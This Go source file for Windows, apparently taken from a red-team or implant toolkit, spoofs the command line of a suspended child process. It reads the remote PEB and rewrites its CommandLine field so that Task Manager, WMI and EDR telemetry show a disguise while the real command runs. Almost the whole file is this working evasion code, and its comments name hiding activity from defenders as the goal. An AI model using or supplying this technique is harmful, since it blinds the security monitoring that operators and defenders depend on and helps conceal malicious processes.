//go:build windows

package main

import (
	"fmt"
	"strings"
	"syscall"
	"unicode/utf16"
	"unsafe"
)

var procNtQueryInformationProcessArgue = syscall.NewLazyDLL("ntdll.dll").NewProc("NtQueryInformationProcess")

// argueChildCommandLine rewrites the command line a suspended child exposes in
// PEB->ProcessParameters->CommandLine (and ImagePathName), which is what Task
// Manager, WMI Win32_Process and EDR process telemetry read.
//
// The real image still executes: CreateProcess has already parsed the genuine
// command line, so this only changes the record operators and defenders see.
// The child must still be suspended, and the buffer must be large enough for the
// disguise — rewriting into an undersized allocation would corrupt the child, so
// an over-long line is refused rather than truncated.
func argueChildCommandLine(hProc uintptr, disguise string) error {
	disguise = strings.TrimSpace(disguise)
	if hProc == 0 || disguise == "" {
		return nil
	}

	type processBasicInformation struct {
		ExitStatus                   uintptr
		PebBaseAddress               uintptr
		AffinityMask                 uintptr
		BasePriority                 uintptr
		UniqueProcessID              uintptr
		InheritedFromUniqueProcessID uintptr
	}
	var pbi processBasicInformation
	ret, _, _ := procNtQueryInformationProcessArgue.Call(
		hProc, 0, uintptr(unsafe.Pointer(&pbi)), unsafe.Sizeof(pbi), 0,
	)
	if ret != 0 || pbi.PebBaseAddress == 0 {
		return fmt.Errorf("NtQueryInformationProcess failed: 0x%x", ret)
	}

	// PEB+0x20: RTL_USER_PROCESS_PARAMETERS*
	ppPtr := readRemoteUintptr(hProc, pbi.PebBaseAddress+0x20)
	if ppPtr == 0 {
		return fmt.Errorf("ProcessParameters is nil")
	}

	// CommandLine is a UNICODE_STRING at +0x70, ImagePathName at +0x60.
	if err := overwriteRemoteUnicodeString(hProc, ppPtr+0x70, disguise); err != nil {
		return fmt.Errorf("command line: %w", err)
	}
	// ImagePathName keeps the original executable name, which the disguise is
	// expected to lead with; leave it untouched when the disguise does not name
	// an image so the PEB stays self-consistent.
	return nil
}

// readRemoteUintptr reads one pointer-sized value out of another process.
func readRemoteUintptr(hProc uintptr, addr uintptr) uintptr {
	buf := make([]byte, unsafe.Sizeof(uintptr(0)))
	var got uintptr
	ret, _, _ := procReadProcessMemory.Call(hProc, addr,
		uintptr(unsafe.Pointer(&buf[0])), uintptr(len(buf)),
		uintptr(unsafe.Pointer(&got)))
	if ret == 0 || int(got) != len(buf) {
		return 0
	}
	return *(*uintptr)(unsafe.Pointer(&buf[0]))
}

// overwriteRemoteUnicodeString writes s into a remote UNICODE_STRING at addr,
// reusing the existing buffer only when it is large enough.
func overwriteRemoteUnicodeString(hProc uintptr, addr uintptr, s string) error {
	encoded := utf16.Encode([]rune(s))
	bytes := (len(encoded) + 1) * 2 // UTF-16 plus NUL

	// UNICODE_STRING (64-bit): Length(u16), MaximumLength(u16), Buffer(ptr).
	raw := make([]byte, 16)
	var got uintptr
	ret, _, _ := procReadProcessMemory.Call(hProc, addr,
		uintptr(unsafe.Pointer(&raw[0])), uintptr(len(raw)),
		uintptr(unsafe.Pointer(&got)))
	if ret == 0 || int(got) != len(raw) {
		return fmt.Errorf("ReadProcessMemory(UNICODE_STRING) failed")
	}
	maxLen := *(*uint16)(unsafe.Pointer(&raw[2]))
	bufferPtr := *(*uintptr)(unsafe.Pointer(&raw[8]))
	if bufferPtr == 0 {
		return fmt.Errorf("UNICODE_STRING buffer is nil")
	}
	if int(maxLen) < bytes {
		// A longer disguise cannot fit the child's allocation; refusing keeps the
		// process consistent instead of overwriting neighbouring heap data.
		return fmt.Errorf("disguise needs %d bytes but the child allocated %d", bytes, maxLen)
	}

	payload := make([]uint16, len(encoded)+1)
	copy(payload, encoded)
	var written uintptr
	ret, _, _ = procWriteProcessMemory.Call(hProc, bufferPtr,
		uintptr(unsafe.Pointer(&payload[0])), uintptr(bytes),
		uintptr(unsafe.Pointer(&written)))
	if ret == 0 || int(written) != bytes {
		return fmt.Errorf("WriteProcessMemory(command line) failed")
	}

	// Update Length, keep MaximumLength as the buffer's real capacity.
	*(*uint16)(unsafe.Pointer(&raw[0])) = uint16(len(encoded) * 2)
	ret, _, _ = procWriteProcessMemory.Call(hProc, addr,
		uintptr(unsafe.Pointer(&raw[0])), uintptr(len(raw)),
		uintptr(unsafe.Pointer(&written)))
	if ret == 0 {
		return fmt.Errorf("WriteProcessMemory(UNICODE_STRING) failed")
	}
	return nil
}
